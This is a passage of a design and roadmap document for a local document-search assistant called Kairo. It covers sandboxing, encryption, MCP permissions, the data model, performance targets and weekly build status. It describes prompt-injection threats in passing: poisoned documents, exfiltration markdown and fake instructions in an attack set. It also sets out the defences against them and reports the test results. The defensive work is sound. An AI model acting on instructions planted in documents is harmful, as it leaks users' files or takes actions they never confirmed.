 file contents, emails  ──► [sandboxed parser] ──► text + structure │
 LLM output             ──► [schema validation / sanitizer] ──►    │
 MCP client requests    ──► [capability token + policy engine] ──► │
                                │                                   │
                                └──► [egress gateway] ──► internet  │ cloud models
```
Rule: **data crossing into the trusted zone is validated; data leaving is checked by policy.**

### 14.4 Safe rendering of answers
- Markdown rendered with a strict allowlist renderer: **no raw HTML**, no scripts, no iframes
- **Images:** only local thumbnails generated by Kairo; remote image URLs are never fetched
- **Links:** shown with full URL; clicking asks for confirmation; `javascript:`/`file:`/`data:` links blocked
- **Citations** are internal IDs resolved by core, never raw paths or URLs from model output
- Content Security Policy: `default-src 'self'; img-src 'self' data: kairo:; connect-src ipc:; script-src 'self'`

### 14.5 Parser sandbox
| Platform | Mechanism |
|---|---|
| Windows | **AppContainer with zero capabilities** (low integrity alone is NOT enough: it can still read files and use the network, per SP-3) + Job Object (512 MB, no child processes, kill-on-close, UI limits); worker receives only `LOCALAPPDATA`, `SystemRoot`, `TEMP`, `TMP`, `WINDIR` and its current-drive path, and never opens files: bytes are streamed over a pipe ([ADR-0006](docs/adr/0006-parser-sandbox.md)) |
| macOS | Separate process with App Sandbox entitlements (no network), resource limits |
| Linux | seccomp + namespaces (bubblewrap/landlock), rlimits |

Workers are restarted after N files or any crash. A file that crashes a worker twice is marked "skipped: unsafe or corrupt" and shown to the user.

### 14.6 Action safety layer (for drafts, exports, agents)
Pattern: **the model that reads documents can't act; the part that acts never reads raw documents.** (This is the "dual LLM" pattern.)
1. The reader model proposes an action as structured JSON (e.g. `{"action":"export_table","doc":"id123"}`)
2. The policy engine validates it against an allowlist of action types and parameters
3. The **user confirms** with a clear preview ("Kairo will create `Sharma_FY25.xlsx` in Downloads")
4. Only then does trusted code run the action
5. No action sends data externally (email, upload) in v1; when added, it always requires confirmation and is logged

### 14.7 MCP permission model
- **Transport:** stdio by default (the agent launches `kairo-mcp`); no listening network port
- **Consent:** the first connection from a new client shows a prompt: *"Claude Desktop wants read access to workspace 'Research'. Allow once / Always / Deny"*
- **Scopes per client:** allowed workspaces, read-only, max results per call, max calls per minute, expiry
- **Output filtering:** secrets masked; `sensitivity=secret` chunks never returned; per-call result size cap
- **Bulk-dump detection:** unusual patterns (e.g. hundreds of broad searches) → pause + notify user
- **Audit:** every MCP call shown in the privacy dashboard; one-click revoke
- **Tools exposed:** `search`, `ask`, `get_document` (excerpt only), `get_entity`. No write tools in v1.

### 14.8 Encryption at rest
| Store | Approach |
|---|---|
| SQLite (metadata, chunk text, graph, facts, history) | **SQLCipher** (AES-256); key in OS keychain |
| Tantivy keyword index | **Encrypted `Directory`**: XChaCha20-Poly1305, 64 KiB blocks, lazy decrypt + LRU cache (SP-6: +6% search overhead, tamper & wrong key rejected) → **MVP** |
| Vectors | **Encrypted append-only int8 segment files**, decrypted into RAM (SP-6: 100k vectors load in 53 ms) → **MVP** |
| Master key | Random 256-bit key **wrapped with Windows DPAPI** (current user); per-store subkeys via HKDF; deleting the wrapped key = crypto-shredding |
| Model files | Not secret; integrity-checked |

The MVP **checks whether BitLocker/Device Encryption is on** without admin rights (Shell property `System.Volume.BitLockerProtection`; works on Windows Home, per SP-6) and recommends it if not.

### 14.9 Secure development lifecycle
- Threat model reviewed each phase; security checklist in every PR template
- `cargo clippy`, `cargo-audit`, `cargo-deny`, Semgrep, secret scanning in CI
- **Fuzzing** parsers (`cargo-fuzz`) with corpora of malformed PDFs/DOCX/emails
- **Prompt-injection test suite** in the eval set (poisoned documents must never cause data leaks or actions)
- **External security review before private beta**; pen test before paid launch; bug bounty after v1
- Incident response plan + security contact (`security@kairo…`) + `SECURITY.md`

---

## 15. Privacy & Data Lifecycle

### 15.1 Principles
1. **Local by default.** No content leaves the device unless a workspace is set to Balanced/Power.
2. **Transparent.** Privacy ledger shows every cloud and MCP call: what, when, where.
3. **Minimal.** Only question + top passages, never whole files.
4. **No training on user data. Ever.**
5. **User controls retention.** History auto-deletes after a set time (default 90 days); "pause history" switch.

### 15.2 What is stored, and where
| Data | Location | Encrypted | Retention |
|---|---|---|---|
| Index (text, vectors, graph) | `%LOCALAPPDATA%\Kairo` / `~/Library/Application Support/Kairo` | Yes (§14.8) | Until source deleted or folder removed |
| Question history | Same, SQLCipher | Yes | User-set (default 90 days) |
| Privacy ledger | Same | Yes | 1 year (user can clear) |
| Account info | Kairo Cloud (email, plan) | Yes | Until account deletion |
| Usage reports | The founder's Supabase project (ADR-0022) | n/a | Key activation once (random install id, key id, plan, version); weekly counts only if the user opts in; **never content** |

### 15.3 Lineage and complete deletion
Every derived item records its sources in a `lineage` table:
```
chunk ← document · vector ← chunk · edge ← chunk · summary ← {chunks/docs}
fact ← {chunk | user} · cached_answer ← {chunks}
```
- **Delete a file** → cascade removes chunks, vectors, edges, cached answers; **summaries that used it are regenerated**; facts that depended only on it are removed
- **Remove a folder / workspace** → same cascade, plus secure index compaction
- **"Forget everything"** → deletes all Kairo data and the encryption key (crypto-shredding)
- **Automated test** in CI: index a file → delete it → assert no trace in any store (text, vectors, keyword terms, graph, summaries, caches)

### 15.4 Compliance roadmap
- v1: GDPR & India DPDP Act–ready policy; data export & delete; DPA for Teams
- v2: SOC 2 Type I → Type II (Kairo Server / cloud proxy); HIPAA-ready deployment guide

---

## 16. Tech Stack

| Layer | Choice | Why |
|---|---|---|
| Desktop shell | **Tauri 2** (Rust) | Small, fast, secure, cross-platform, signed updater |
| UI | **React + TypeScript + Vite + Tailwind + shadcn/ui** | Fast development, premium look |
| Markdown rendering | `react-markdown` **without raw HTML**, custom link/image components | Safe rendering (§14.4) |
| Document viewer | pdf.js (sandboxed, local only) + built-in DOCX/text viewer | Highlight cited passage; no external app launch |
| Graph visualization | **Sigma.js** / Cytoscape.js | Large graphs |
| Core engine | **Rust** (`tokio`) | Speed, memory safety, small binaries |
| Keyword search | **Tantivy** | Fast BM25 + prefix search, pluggable storage |
| Vector search | **Own encrypted int8 store + brute force** (LanceDB dropped in SP-6) | Simple, encrypted, 2.5 ms @100k chunks; ANN index only above ~1M chunks |
| Metadata / graph / facts | **SQLite + SQLCipher** (`rusqlite`) | Reliable, encrypted, single file |
| Embeddings / rerank / small models | **ONNX Runtime** via `ort` (DirectML / CUDA / CoreML) + `tokenizers` | Fast on CPU & GPU, no Python |
| Local LLM | **llama.cpp** via Rust bindings, **Vulkan backend by default** + CPU fallback; no CUDA in MVP (SP-1: Vulkan 76–107% of CUDA, +18 MB vs 751 MB); VRAM-aware auto-config (flash attention, ubatch 256, layers from free VRAM) | Any GPU vendor, small installer, prompt caching, no network port |
| Parsing | pdfium (`pdfium-render`), `calamine`, zip + `quick-xml`, `mail-parser` | Rust-native, sandboxable |
| OCR | Tesseract / PaddleOCR (ONNX) local; NVIDIA OCR cloud | |
| File watching | `notify` | Cross-platform |
| Hashing | BLAKE3 | Very fast |
| Secrets | `keyring` crate (Windows Credential Manager / macOS Keychain / Secret Service) | |
| Graph algorithms | `petgraph` (Rust); Python `igraph`/`leidenalg` in ml-worker if needed | |
| MCP server | Official MCP Rust SDK (or TS SDK if Rust SDK lacks features) | Standard protocol |
| Optional ML worker | Python 3.12 + `uv` | Experiments, L2 extraction prototypes, evaluation |
| Cloud proxy | Rust (`axum`) or FastAPI + PostgreSQL + Redis | Auth, metering, billing |
| Auth & billing | Clerk / Supabase Auth + **Stripe** / **Razorpay** | |
| Usage reports | Supabase `report()` function behind row-level security, sent through the egress gateway (ADR-0022) | |
| Crash reporting | Sentry with content scrubbing, opt-in | |
| CI/CD | GitHub Actions; Windows code signing; Apple notarization | |
| Testing | `cargo test`, `cargo-fuzz`, Vitest, Playwright, eval harness | |
| Security tooling | `cargo-audit`, `cargo-deny`, Semgrep, gitleaks | |

---

## 17. Repository Structure

```
kairo/
├── README.md
├── SECURITY.md
├── LICENSE
├── THIRD_PARTY_LICENSES.md
├── Cargo.toml                      # Rust workspace
├── .github/workflows/              # lint, test, fuzz, audit, eval, build, sign, release
├── apps/
│   ├── desktop/
│   │   ├── src-tauri/              # shell: hotkey, tray, IPC commands, updater
│   │   └── ui/                     # UI: plain HTML/CSS/JS, no build step (ADR-0015); planned features:
│   │       ├── features/command-bar/
│   │       ├── features/instant-results/
│   │       ├── features/chat/
│   │       ├── features/viewer/
│   │       ├── features/graph/
│   │       ├── features/settings/
│   │       └── features/privacy/   # ledger, MCP grants, offline switch
│   ├── web/                        # marketing site: static, no third-party requests (ADR-0017)
│   └── cloud-proxy/
├── crates/
│   ├── kairo-core/                 # daemon: wiring, lifecycle, scheduler
│   ├── kairo-ipc/                  # pipe/IPC protocol, auth tokens
│   ├── kairo-ingest/               # discovery (parallel walk), watcher, filters, chunker
│   ├── kairo-parse/                # sandboxed worker binary + parsers
│   ├── kairo-sandbox/              # per-OS sandbox setup
│   ├── kairo-index/                # tantivy, lancedb, sqlite, lineage, encryption
│   ├── kairo-graph/                # entities, relations, resolution, communities
│   ├── kairo-query/                # instant lane, router, retrievers, fusion, rerank, verify
│   ├── kairo-models/               # onnx runtime, llama.cpp runner, model registry, downloads
│   ├── kairo-policy/               # privacy levels, MCP scopes, action allowlist
│   ├── kairo-egress/               # the only network client; allowlist, redaction, ledger
│   ├── kairo-secrets/              # secret scanning rules, masking
│   └── kairo-mcp/                  # MCP server binary
├── ml/                             # optional Python worker (experiments, L2 prototypes)
├── eval/
│   ├── datasets/                   # synthetic, public, injection-attack sets
│   ├── harness/
│   └── reports/
├── fuzz/                           # cargo-fuzz targets + malformed file corpora
├── config/
│   ├── models.yaml
│   ├── exclusions.yaml
│   └── secret_rules.yaml
└── docs/
    ├── architecture.md
    ├── threat-model.md
    ├── adr/
    └── brand/                      # logo mark (kairo-mark.svg); icons: scripts/make_icons.py
```

---

## 18. Data Model

```sql
-- Sources & documents
CREATE TABLE workspaces (id TEXT PRIMARY KEY, name TEXT, privacy_level TEXT, created_at INTEGER);
CREATE TABLE sources    (id TEXT PRIMARY KEY, workspace_id TEXT, type TEXT, path TEXT, added_at INTEGER);
CREATE TABLE documents  (id TEXT PRIMARY KEY, source_id TEXT, path TEXT, title TEXT, mime TEXT,
                         size INTEGER, mtime INTEGER, content_hash TEXT, indexed_at INTEGER,
                         status TEXT,            -- indexed | skipped | error
                         skip_reason TEXT, acl TEXT);
CREATE TABLE chunks     (id TEXT PRIMARY KEY, document_id TEXT, ord INTEGER, text TEXT,
                         context_header TEXT, page INTEGER, section TEXT, token_count INTEGER,
                         sensitivity TEXT,       -- normal | personal | secret
                         embedding_model_id TEXT);

-- Graph
CREATE TABLE entities   (id TEXT PRIMARY KEY, type TEXT, name TEXT, aliases TEXT,
                         canonical_key TEXT, confidence REAL, created_at INTEGER);
CREATE TABLE edges      (id TEXT PRIMARY KEY, src_id TEXT, dst_id TEXT, type TEXT, label TEXT,
                         source_chunk_id TEXT, confidence REAL, extracted_by TEXT,
                         valid_from INTEGER, valid_to INTEGER, created_at INTEGER);
CREATE INDEX edges_src ON edges(src_id, type);
CREATE INDEX edges_dst ON edges(dst_id, type);
CREATE TABLE merge_log  (id TEXT PRIMARY KEY, kept_id TEXT, merged_id TEXT, score REAL,
                         decided_by TEXT, created_at INTEGER);

-- Summaries, facts, cache
CREATE TABLE summaries  (id TEXT PRIMARY KEY, scope TEXT, scope_id TEXT, level INTEGER,
                         text TEXT, updated_at INTEGER, stale INTEGER DEFAULT 0);
CREATE TABLE facts      (id TEXT PRIMARY KEY, subject_id TEXT, predicate TEXT, object TEXT,
                         source TEXT, author TEXT, trust REAL, review_state TEXT,
                         valid_from INTEGER, valid_to INTEGER, created_at INTEGER);
CREATE TABLE answer_cache (id TEXT PRIMARY KEY, query_hash TEXT, answer TEXT, created_at INTEGER);

-- Lineage: every derived item → its sources (powers complete deletion)
CREATE TABLE lineage    (derived_type TEXT, derived_id TEXT, source_type TEXT, source_id TEXT);
CREATE INDEX lineage_src ON lineage(source_type, source_id);

-- Privacy & security
CREATE TABLE privacy_ledger (id TEXT PRIMARY KEY, ts INTEGER, channel TEXT,   -- cloud | mcp
                             destination TEXT, workspace_id TEXT, bytes INTEGER,
                             chunk_ids TEXT, redactions INTEGER, purpose TEXT);
CREATE TABLE mcp_grants (client_id TEXT PRIMARY KEY, client_name TEXT, workspaces TEXT,
                         max_results INTEGER, rate_per_min INTEGER, expires_at INTEGER,
                         revoked INTEGER DEFAULT 0, created_at INTEGER);

-- Usage & quality
CREATE TABLE queries    (id TEXT PRIMARY KEY, text TEXT, route TEXT, latency_ms INTEGER,
                         confidence TEXT, feedback INTEGER, created_at INTEGER);
```
Keyword index lives in Tantivy (encrypted Directory) and vectors in Kairo's encrypted int8 segment files, both keyed by `chunk_id`. All SQLite data is encrypted with SQLCipher (build on Windows needs native Perl, per SP-6).

---

## 19. Performance Targets & Budgets

| Metric | Target | Notes |
|---|---|---|
| Installer size | **< 50 MB** (models downloaded separately) | Rust + Tauri + ONNX Runtime + pdfium |
| Core memory (no LLM) | **< 500 MB idle** with meaning search loaded · **< 1.1 GB while answering** (+ ranking engine, unloaded after 3 idle minutes) | Was < 150 MB. The multilingual embedder's 250k-token vocabulary alone is ~400 MB (Phase 1 exit follow-up, `eval/reports/phase1-exit.md`) |
| Hotkey → command bar visible | **< 150 ms** | App resident in tray |
| Keystroke → instant results (p95, 100k chunks) | **< 100 ms** | Instant lane |
| File-name search after install | **< 1 minute** | Parallel walk (SP-4: 227k files in ≤ 2 s on NVMe; HDD to be measured in SP-8) |
| Indexing throughput (Lite tier, text PDFs) | **≥ 30 pages/s** | Parallel workers |
| Indexing 10,000 mixed files | **< 90 min**, PC stays responsive | Resource governor. Keyword index first (minutes), embeddings after |
| Embedding throughput (SP-2, SP-8) | **Lite ≥ 8 chunks/s** (2 slow cores) · **Standard CPU ≥ 30/s** (4 threads, int8) · **GPU ≥ 80/s** (DirectML) | Was 200/s, revised after measurement (ADR-0005, ADR-0011) |
| Query embedding latency | **< 10 ms** (CPU) | SP-2: 3.6 ms p50 |
| Answer-lane retrieval (hybrid + rerank, CPU) | **p50 < 1.2 s · p95 < 2.5 s** | Was < 300 ms p95. The cross-encoder costs ~140 ms per passage on CPU (8 passages). A smaller multilingual reranker was 1.7× faster but lost quality (MRR 0.952 → 0.912; Hindi/Gujarati 0.992 → 0.910), so quality wins. Generation (seconds) dominates the wait anyway |
| First answer token, local warm (Standard) | **< 1.5 s** | SP-1: ~0.8 s derived for a 1,850-token prompt (3B, Vulkan, RTX 3050 4 GB) |
| First answer token, cloud | **< 1.5 s** | |
| Index size on disk | **≤ 30% of extracted text on real documents** (~2,400-character chunks) | int8 vectors are 384 bytes per chunk. On the synthetic exit-check corpus (~560-byte chunks) the ratio is 119%, which isn't representative; re-measure on real documents |
| Battery impact (idle, indexed) | Negligible | No polling; event-based watcher |

**Performance budgets in CI:** benchmarks for instant search, indexing throughput and memory run on every PR. A regression beyond 10% fails the build.

---

## 20. Reliability & Recovery

- **Crash-safe writes:** SQLite WAL; Tantivy and vector-segment commits coordinated through a job journal; incomplete jobs replayed on restart
- **Index versioning:** every store has a schema version; migrations are tested, reversible, and run in the background
- **Integrity checks:** weekly idle-time check (`PRAGMA integrity_check`, index/metadata consistency); repair or rebuild only damaged parts
- **Rebuild from sources:** the index is always rebuildable from the original files (it's a cache, not the master copy), except user facts/corrections, which are **backed up separately** (encrypted export)
- **Embedding model changes:** dual-index transition (§9.3), no downtime
- **Watchdog:** kairo-app restarts kairo-core if it stops responding; workers restarted automatically
- **Safe mode:** if the core crashes repeatedly at startup, it starts with indexing paused and offers a diagnostics bundle
- **Diagnostics bundle** (user-initiated): logs, versions, timings, **no content**, previewed before sending
- **Large-scale edge cases tested:** 500k files, 50 GB mailbox, long Windows paths (> 260 chars), non-English file names, locked/in-use files, files changing during parsing

---

## 21. Evaluation & Quality

**Rule: no feature ships unless it beats the previous version on the evaluation set, stays within the performance budget and passes the security suite.**

### Datasets
1. **Real questions from 5–10 friendly professionals** collected in Week 1 (anonymized; their documents never leave their machine; only scores are shared). Synthetic data alone often overstates quality by 20–30 points.
2. **Synthetic corpus**: generated contracts, invoices, email threads, project docs with known facts.
3. **Public corpora**: e.g. public contracts (CUAD), financial filings, multi-hop QA sets.
4. **Multilingual set**: Hindi/Gujarati/mixed-language documents and questions.
5. **Attack set**: poisoned documents (prompt injection, data-exfiltration markdown, fake instructions), malformed files.

### Metrics
| Area | Metric | MVP target | v1 target |
|---|---|---|---|
| Retrieval | Recall@10 | ≥ 85% | ≥ 92% |
| Retrieval | MRR | ≥ 0.6 | ≥ 0.75 |
| Answer | Correctness (LLM judge + human spot-check) | ≥ 80% | ≥ 90% |
| Answer | Faithfulness (claims supported) | ≥ 90% | ≥ 97% |
| Answer | Citation precision | ≥ 85% | ≥ 95% |
| Abstention | Correct "I don't know" on unanswerable | ≥ 70% | ≥ 90% |
| Multi-hop | Correctness | baseline | +20 pts vs no-graph |
| **Security** | Attack-set documents causing a leak, remote fetch or unconfirmed action | **0** | **0** |
| **Privacy** | Deletion test leaves any trace | **0** | **0** |

### Process
- Eval harness runs in CI on every PR touching `kairo-query`, `kairo-graph`, `kairo-ingest`
- Results posted as PR comments; a drop beyond 2 points fails the build; any security failure blocks merge
- Weekly human review of 50 random answers

---

## 22. Roadmap (Week by Week)

### Phase 0: Foundation & Prototypes (Weeks 1–2)

**Week 1: Foundation**
- [x] Repository structure, `.gitignore`, `.editorconfig`, PR template with security checklist
- [x] `SECURITY.md`, threat model v1 (`docs/threat-model.md`)
- [x] Architecture decision records: ADR-0001 Rust core, ADR-0002 no TCP ports, ADR-0003 single egress gateway
- [x] Config files: `config/exclusions.yaml`, `config/secret_rules.yaml`, `config/models.yaml`
- [x] Evaluation harness (`eval/`) with synthetic corpus generator, golden questions (incl. attack set) and BM25 baseline
- [x] CI workflow (eval + Rust lint/test/audit)
- [x] Install Rust toolchain; Rust workspace skeleton compiles (`crates/kairo-core`)
- [ ] Trademark & domain search for "Kairo"; reserve handles
- [ ] Start code-signing certificate purchase (verification can take weeks)
- [ ] **Collect real questions** from 5–10 professionals (template: `eval/datasets/real/README.md`)
- [ ] Customer interviews (target 15) to decide first niche: legal vs CA

**Week 2: Prototypes ("spikes").** Each one ends with an ADR recording the numbers and the decision. Plans: [`docs/spikes/`](docs/spikes/README.md)

| # | Spike | Question it answers | Pass criteria |
|---|---|---|---|
| SP-1 ✅ | GPU backend & installer size | Can local AI run on NVIDIA/AMD/Intel without a huge installer? | **Passed:** Vulkan 76–107% of CUDA speed (after tuning), +18 MB compressed vs CUDA 751 MB; no CUDA add-on in MVP ([ADR-0004](docs/adr/0004-llm-backend.md)) |
| SP-2 ✅ | Multilingual embedding model | Which small model is fast enough on CPU and good in English + Hindi/Gujarati? | **multilingual-e5-small int8:** 92% R@1 / 98% R@5 multilingual (BM25 ~35%), 3.6 ms queries. **200 chunks/s target was unrealistic:** 33/s CPU, 95/s GPU (DirectML) ([ADR-0005](docs/adr/0005-embedding-model.md)) |
| SP-3 ✅ | Windows parser sandbox | Does pdfium run sandboxed with no file/network access? | **Passed with AppContainer** (low integrity alone leaks files + network); all malicious files contained; overhead ~0.1 ms/file ([ADR-0006](docs/adr/0006-parser-sandbox.md)) |
| SP-4 ✅ | Windows Search bootstrap | Can Rust read file names from the Windows Search index quickly? | **Index rejected:** parallel walk listed 227k files in 0.4–2.0 s vs index 15.7 s with 89% coverage and no D:\ ([ADR-0007](docs/adr/0007-file-discovery-bootstrap.md)) |
| SP-5 ✅ | Core process model | Separate background daemon vs core inside the app | **Passed:** separate daemon; p50 19 µs round trip; 6.8 MB; 0 sockets ([ADR-0008](docs/adr/0008-core-process-model-ipc.md)) |
| SP-6 ✅ | Index encryption | Encrypted Tantivy `Directory` vs encrypted container | **Passed:** encrypted Directory +6% search overhead; vectors as encrypted flat file (2.5 ms brute force @100k), **LanceDB dropped**; DPAPI-wrapped key ([ADR-0009](docs/adr/0009-encryption-at-rest.md)) |
| SP-7 ✅ | Cloud placeholder detection | Can we detect OneDrive/Dropbox "files on demand" without triggering downloads? | **Passed:** 1,000/1,000 detected, 0 downloads from scanning. But *opening* a file downloads it, and `FILE_FLAG_OPEN_NO_RECALL` is ignored ([ADR-0010](docs/adr/0010-cloud-placeholder-detection.md)) |
| SP-8 🟨 | Performance on a cheap laptop | Are §19 targets realistic? | **Simulated on 2 E-cores** (no spare laptop; VM unusable): discovery 2 s, encrypted search +16%, parsing 1.3 ms ✅; embeddings 9.7 chunks/s and CPU-only 3B ≈ 2 min to first token ⚠️ ([ADR-0011](docs/adr/0011-low-end-performance.md)); cold run + CI pending |

- **Exit:** eval harness runs with a baseline; all 8 spikes have an ADR (accepted, or plan changed)

### Phase 1: MVP (Weeks 3–10)
- **Week 3:** SQLite + SQLCipher schema (native Perl on build machines, per SP-6), migrations, lineage; encrypted Tantivy Directory + DPAPI-wrapped master key (SP-6); ingest filters (exclusions, secrets, cloud placeholders); BLAKE3 change detection
  - **Status (2026-11-28):**
    - ✅ `kairo-secrets`: rules from `config/secret_rules.yaml`, Luhn/Verhoeff validation, masking (7 tests)
    - ✅ `kairo-ingest`: exclusion filters, parallel walk, cloud-placeholder guard `open_for_read`, BLAKE3 change detection (10 tests); `kairo-core scan` lists 228k files in 1.6 s
    - ✅ `kairo-store`: schema v1, migrations, lineage, **complete-deletion test passing** (4 tests); refuses to run unencrypted in release builds
    - ✅ `kairo-keys`: protected data folder (user + SYSTEM only), DPAPI-wrapped master key, crypto-shred (3 tests)
    - ⏳ SQLCipher build: CI job added; local build waits for Strawberry Perl (manual step 2b)
    - ⏳ Encrypted Tantivy Directory (port from SP-6): moved to start of week 4
- **Week 4:** Sandboxed parse worker (design from SP-3); PDF (pdfium), DOCX, TXT/MD, XLSX/CSV, PPTX; fuzzing targets
  - **Status (2026-11-28):**
    - ✅ `kairo-index`: encrypted Tantivy directory (XChaCha20-Poly1305, 64 KiB blocks, shared 64 MB LRU cache), HKDF-derived index key, multilingual tokenizer (Hindi/Gujarati words kept whole), lenient query parsing, **delete + purge physically removes chunks** (7 tests)
    - ✅ `kairo-parse`: pure parsers for DOCX (with headings), PPTX (per slide), XLSX (per sheet), text (UTF-8/UTF-16), plus PDF via PDFium in the worker; zip-bomb guard, DOCTYPE rejection, text cap; AppContainer + Job Object broker with timeouts, crash/hang recovery, recycling and the cloud-placeholder guard (7 unit + 6 sandbox tests)
    - ✅ Fuzzing: stable mutation fuzzer in `cargo test` (raw + structure-aware; **0 panics in 40,000 inputs**), `cargo-fuzz` targets + nightly CI job
    - 🔎 Fuzzing found **2 bugs in calamine 0.30.1** (XLSX): integer overflow on huge cell references and an unchecked shared-string index. Blocked by a new `xlsx_guard` validation pass (backlog X22)
    - ⏳ PDF tests need `pdfium.dll` (skipped in CI until a download step is added)
- **Week 5:** Tantivy keyword index + **instant lane**; parallel-walk discovery (SP-4); structure-aware chunker + context headers
  - **Status (2026-11-28):**
    - ✅ `kairo-chunk`: structure-aware chunker (never crosses pages/slides/sheets; paragraphs → sentences incl. Hindi danda → hard split with overlap), context headers like `[acme_msa.pdf › Termination › p.4]` (6 tests)
    - ✅ `kairo-core index <folder>`: discovery → change check (size/mtime, then BLAKE3) → pool of sandboxed parse workers → chunk → secret scan → encrypted store + index; deleted files removed with purge. **94 eval docs in 0.68 s with 4 workers; re-run of unchanged folder 0.05 s**
    - ✅ `kairo-core search "…"`: results grouped per document, best-content-chunk snippets, secrets masked (`[SECRET:nvidia-api-key]`), **0.5–0.8 ms** per query in-process; `--json` mode for the eval harness
    - ✅ End-to-end test: index → search → secret masking → unchanged skip → edit re-index → delete + purge with no trace (59 tests total)
    - 📊 **First eval of the real engine** (`synthetic_v1`): v0 Recall@10 79.0% (file-name chunks dominated) → v1 **88.6%** after content-first scoring (Python BM25 baseline 85.7%; MVP target 85% ✅). Lookup 100%. Multi-hop 0% and newest-first 0% remain (graph + date awareness, Phases 3–4). `multilingual_v1`: 36.7% keyword-only, as expected until embeddings (week 6)
    - 🐞 Fixed along the way: concurrent AppContainer profile creation failed with `E_UNEXPECTED` (now serialized); test binaries live deeper in newer Cargo (worker lookup walks up)
    - ⏳ `.eml` read as plain text until the email parser (Phase 3)
- **Week 6:** ONNX multilingual embeddings (model from SP-2) + encrypted int8 vector store (SP-6); hybrid retrieval + RRF; reranker
  - **Status (2026-11-28):** see [ADR-0012](docs/adr/0012-hybrid-retrieval-reranking.md)
    - ✅ `kairo-embed`: multilingual-e5-small int8 via ONNX Runtime in Rust; model files pinned by revision + SHA-256 (`config/models.json`, `scripts/fetch_models.py`) and verified on every open (tampered model refused)
    - ✅ `kairo-vectors`: encrypted append-only int8 segments (XChaCha20-Poly1305, segment number as AAD, no plaintext ids on disk), exact search, compaction after deletions (3 tests)
    - ✅ Deep lane `kairo-core embed` (also runs after `index`): crash-safe ordering; secret chunks embedded with secrets masked. Eval docs 44 chunks/s; real 500-token chunks 8.5/s on CPU
    - ✅ Hybrid search (RRF k=60) is the default once vectors exist; `--mode keyword|vector|hybrid`
    - ✅ SP-9 reranker spike → `--rerank` with gte-multilingual-reranker-base (Apache-2.0), top 10 chunks
    - ✅ Results say **why** they matched (words + meaning / words / similar meaning) instead of raw scores; **near-duplicates fold** ("also as: X.pdf")
    - 📊 `synthetic_v1`: hybrid R@10 **89.5%**, MRR 0.792 → with rerank MRR **0.936**, R@5 89.5%. `multilingual_v1`: keyword 36.7% → hybrid R@10 **100%** → with rerank MRR **0.992**
    - 🐞 Fixed: concurrent searches failed on Windows ("Access is denied"): the encrypted directory didn't delegate Tantivy's lock (regression test fails without the fix). Index writer is now created lazily, so searches never take the writer lock
    - ✅ SQLCipher builds with Strawberry Perl; `cargo build -p kairo-core --features sqlcipher` gives a fully encrypted CLI
    - ⏳ Vector search never returns "nothing": abstention belongs in the answer lane (week 7). Newest-first still 38% (date awareness, Phases 3–4)
- **Week 7:** llama.cpp runner (backend from SP-1; no network, warm-up on hotkey, prompt caching); egress gateway + NVIDIA BYO key; grounded generation with citations
  - **Status (2026-11-28):** see [ADR-0013](docs/adr/0013-answer-lane-local-llm-egress.md)
    - ✅ `kairo-llm`: llama.cpp (llama-cpp-2, built from source) in a **sandboxed worker**: AppContainer with no network, model folder read-only, Job Object memory cap; JSON-lines protocol; **VRAM-aware auto-config** (ADR-0004); **prompt caching** (KV prefix reuse); GGUF SHA-256 verified before load
    - ✅ `kairo-sandbox`: the AppContainer + Job Object launcher, extracted from `kairo-parse` and shared by parsers and the LLM
    - ✅ `kairo-egress`: the **only network code**: allowlisted HTTPS (NVIDIA), no redirects, secrets + personal data redacted, **fails closed** if a secret remains, **privacy ledger written before sending**; NVIDIA chat provider
    - ✅ `kairo-core ask "…"` (local) / `--cloud`: retrieve → rerank → abstain if nothing relevant → fenced, numbered, secret-masked sources → generate → **citations validated**, images/links stripped. `key set|remove nvidia` (hidden input, DPAPI) and `ledger`
    - 📊 Answer eval (27 questions, local 3B on CPU): **74% pass, 0 leaks**. Lookup, newest-version, multilingual, prompt-injection, secret and unanswerable all 100%; sums abstain (to be computed in code); multi-hop 25% (graph, Phases 3–4)
    - ⚠️ CPU answers take ~25 s; the Vulkan build (manual step 21) is needed for ~1–2 s on the RTX 3050. Cloud answers are untested until an NVIDIA key is added (step 22)
- **Week 8:** Layered citation check; abstention; secret masking; safe markdown renderer + CSP
  - **Status (2026-11-28):** see [ADR-0014](docs/adr/0014-answer-verification-safe-rendering.md)
    - ✅ **Tier-1 citation check** (`verify.rs`) on every sentence: numbers (normalised ₹/Indic digits/number words) and names must be in the cited source. Wrong citations are **corrected**; unsupported sentences are **removed** and shown to the user ("not in your files: 45"); uncited claims get ⚠
    - ❌→📝 **SP-10:** small local NLI models keep only 39–45% of true claims, so they aren't used as a filter. Tier 2 = cloud judge (opt-in) now, local LLM judge after Vulkan
    - ✅ **Abstention** when the model abstains, more than half of sentences are unsupported, or nothing checkable is left; **confidence label** (High/Medium/Low) and **"as of" date** on every answer
    - ✅ **Secrets masked in the reply too**; the CLI never shows unverified text (no raw streaming)
    - ✅ **Prompt-injection scrubbing** (`scrub.rs`, EN + HI) before any model sees a source, with a visible "Kairo ignored N instruction(s)" notice
    - ✅ **Safe renderer** (`render.rs`): the core produces escaped allowlist HTML (no raw HTML, images or anchors; URLs as text; dangerous schemes blocked; bidi stripped); citations are internal ids; strict app **CSP** with no `unsafe-*`; `ask --html` export
    - 📊 New committed **attack set `attacks_v1`** (12 docs, 13 questions): **13/13 pass, 0 leaks** (62% and 1 leak without scrubbing). `synthetic_v1` unchanged at 74%, 0 leaks
- **Week 9:** Tauri UI: command bar, instant results, chat, **built-in viewer with passage highlight**, folder picker, indexing progress with skip reasons
  - **Status (2026-11-28):** see [ADR-0015](docs/adr/0015-desktop-app-tauri-ui.md). Run it with `cargo run -p kairo-app`
    - ✅ **Desktop app** (`apps/desktop`, Tauri 2.12) with the core embedded as a library (`kairo-core/src/lib.rs`, shared with the CLI): no network port, models stay loaded
    - ✅ **Command bar + instant results:** search as you type (debounced, stale replies dropped), match labels, folded duplicates, keyboard navigation (Ctrl K, arrows, Esc)
    - ✅ **Chat with checked answers:** Enter asks; the UI shows progress (finding → writing → checking) but **never raw model text**; citations and sources open the passage; optional Cloud AI toggle only when a key is saved
    - ✅ **Search stays instant while the model writes:** `ask` split into prepare (locked) → generate (unlocked) → finish (locked); embedding runs in 128-chunk steps
    - ✅ **Built-in viewer** (`view.rs`): the whole document as text, cited passage outlined and scrolled to, question words highlighted (prefix/Devanagari aware), secrets masked, page markers
    - ✅ **Native folder picker** (in Rust) + **indexing progress** (reading / understanding meaning) and a summary with **every skip reason**; per-folder "not fully indexed" list
